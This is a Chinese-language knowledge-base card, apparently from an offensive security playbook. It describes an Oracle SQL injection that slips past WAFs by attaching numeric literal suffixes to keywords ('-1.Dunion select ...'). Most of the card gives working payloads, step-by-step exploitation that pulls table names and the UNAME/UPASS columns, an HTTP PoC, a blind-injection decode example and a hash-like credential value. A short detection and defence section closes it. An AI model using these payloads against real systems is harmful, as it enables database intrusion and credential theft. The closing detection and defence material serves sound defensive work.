---
id: web-generic-sqli-oracle-numeric-literal-suffix-union-waf-bypass
title: Oracle 数字字面量后缀粘连关键字：-1.Dunion/-1.Funion 把 union 并入数字 token，绕过按空白或词边界匹配的 WAF
type: scenario
domain: web
path: web/generic/sqli
technique: oracle-numeric-literal-suffix-keyword-glue
tags:
- sqli
- oracle
- waf-bypass
- lexical
- union
- obfuscation
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V879
  verified_at: '2026-11-16T22:37:27+08:00'
  notes: 已对照原文与全部8张图片核对：%2E/%44/%46/%64/%66（. D F d f）后缀 fuzz、2Dunion 在 Navicat 返回3行、-1.Dunion 在靶场回显 user_tables 表名 ADMIN 均与截图一致；union ALL select DISTINCT 与 decode/ascii/chr/instr/rpad 盲注示例无误。原文未在安全狗上直接验证后缀粘连对 WAF 放行，卡内已注明该部分为按规则条件成立的结论、confidence medium；WAF 侧未复现。
url: /docs/web/generic/sqli/web-generic-sqli-oracle-numeric-literal-suffix-union-waf-bypass/
draft: false
kb_aliases:
- Oracle 注入 1Dunion
- Dunion 绕过
- Oracle union 粘连数字
- Oracle 数字字面量后缀绕过 WAF
- BINARY_DOUBLE 后缀 union
- 尾随小数点 union
---

## 一句话结论

Oracle 允许数字字面量带尾随小数点（`1.`）以及 BINARY_FLOAT/BINARY_DOUBLE 类型后缀（`1f`/`1F`/`1d`/`1D`），词法分析会把这些字符并进数字 token、其后不需要空白；因此数字型注入点写 `-1.Dunion select ...`（或 `-1.union`、`-1.Funion`、`-1.dunion`、`-1.funion`）时，Oracle 正常把 `union` 当关键字执行，而按「关键字前必须有空白/词边界」做正则匹配的 WAF 看到的是粘连单词 `-1.Dunion`，规则失配放行。

## 原理

- Oracle SQL 数字字面量的词法规则：`1.` 尾随小数点是合法 NUMBER；`1f`/`1F` 是 BINARY_FLOAT 字面量，`1d`/`1D` 是 BINARY_DOUBLE 字面量。后缀字符属于字面量 token 本身，词法分析不要求其后有空白。
- 因此 `-1.Dunion select ...` 在 Oracle 中的语义是 `-1.D`（BINARY_DOUBLE 的 -1.0）+ 关键字 `union` + `select`。原文在 Navicat 执行 `SELECT * FROM USERS where id = 2Dunion select * from USERS;` 正常返回三行；网页靶场 `id=-1.Dunion select null,to_nchar(table_name),null,null from user_tables --` 回显表名 `ADMIN`，SQL 侧完全可用。
- WAF 侧的失配条件：规则依赖 `union` 前存在空白或词边界（如 `union\s+select`、`\bunion\b`、`(?:\s|^)union`）。`D`/`F`/`d`/`f` 是词字符，`1.Dunion` 中 `union` 前不是空白；`.` 同理把 `union` 粘在 `-1.` 后面。若 WAF 只做无边界子串匹配 `union`，本技巧无效。
- 原文对 `id=1(fuzz点)union select` 做全字符 URL 编码 fuzz，确认 `%2E %44 %46 %64 %66`（解码为 `. D F d f`）插入后 SQL 均正常执行；`%09 %0A %0B %0C %0D` 等空白字符也可替代空格（该部分与既有安全狗空白绕过卡重合，不重复建卡）。
- 同篇还演示了冗余关键字噪声：`union ALL select DISTINCT null,to_nchar(UNAME),to_nchar(UPASS),null from ADMIN` 正常取数。`ALL`/`DISTINCT` 打破严格的 `union\s+select` 邻接匹配，而 Oracle 语义不变。
- 前提是注入点位于数字上下文：payload 必须以数字字面量开头（如 `id=-1`、`id=1`），后缀只能粘在数字上，字符串型注入点不适用。

## 触发条件

- 后端为 Oracle（数字字面量后缀与尾随点语法成立）。
- 注入点为数字型，或在数字常量之后可控拼接 SQL 的位置，能插入 `union select`。
- WAF 的拦截规则以空白/词边界定位 `union`（如 `union\s+select`、`\bunion\b`），且未对「数字后缀粘连关键字」做词法级检测。
- 注入结果能通过 union 回显、布尔或报错通道观察。

## 利用步骤

1. 基线：`id=-1 union select null,null,null from dual` 被 WAF 拦截。
2. 改粘连写法：`id=-1.Dunion select null,null,null from dual --`，观察是否放行且页面正常；列数不符时按报错/页面差异调整。
3. 确定回显位，Oracle 字符串列套 `to_nchar()` 规避 UNION 类型不匹配：`id=-1.Dunion select null,to_nchar(user),null,null from dual --`。
4. 取数：`id=-1.Dunion select null,to_nchar(table_name),null,null from user_tables --`，再换 `column_name`、`UNAME`/`UPASS` 等目标表字段。
5. 若目标规则仍命中 `union` 子串，改用冗余关键字噪声 `union ALL select DISTINCT ...`，或结合注释/大小写（视 WAF 规则而定）。
6. 后缀变体按目标校准：`.union`、`Dunion`、`Funion`、`dunion`、`funion` 及组合 `-1.Dunion`。

## PoC

```http
GET /?id=-1.Dunion%20select%20null,to_nchar(table_name),null,null%20from%20user_tables%20-- HTTP/1.1
```

```sql
-- 本地 SQL 验证（原文截图）
SELECT * FROM USERS where id = 2Dunion select * from USERS;
select decode(substr((select user from dual),1,1), chr(83), 1, 0) value from dual;
```

说明：原文截图在本地 Oracle 环境验证了 `2Dunion`/`-1.Dunion` 可执行并回显表名 `ADMIN`、`NF`/`2a61f8bcfe7535eadcfa69eb4406ceb91970`；对安全狗的实际拦截放行在同篇中由注释上下文错位手法完成（见关联卡）。本卡的字面量后缀主要是在 SQL 侧被完整验证的粘连原语，对具体 WAF 是否放行取决于其规则是否检查词边界，故 confidence 标 medium。

## 变体与关联

- [[web-generic-sqli-mssql-scientific-notation-efrom-waf-bypass]]：同族思路，MSSQL 用科学计数法 `3Efrom` 把 `from` 粘到数字字面量上；本卡是 Oracle 的 `D`/`F` 类型后缀与尾随点粘 `union`。
- [[web-generic-sqli-oracle-comment-context-mismatch-safedog-bypass]]：同篇文章的注释上下文错位绕过，二者可组合使用。
- [[web-generic-sqli-oracle-safedog-whitespace-chr-chunked-bypass]]：Oracle 安全狗空白字符 fuzz 与注入通道切换；本卡聚焦词法后缀粘连，不重复。
- 边界：无边界子串匹配的 WAF、SQL 词法级 WAF 会让本技巧失效；仅数字上下文可用。

## 检测与防御

- 检测：参数中出现「数字 + [.DdFf] + union/select」粘连模式（如 `\d[.DdFf]?(union|select)\b`）、数字后紧跟关键字而无空白、`union ALL select DISTINCT` 这类冗余关键字组合。
- 防御：WAF 先做 SQL 词法/语法分析后按 token 匹配，不做字符串正则；应用侧用绑定变量/参数化查询从根源消除拼接注入；数据库账号最小权限；统一错误页。
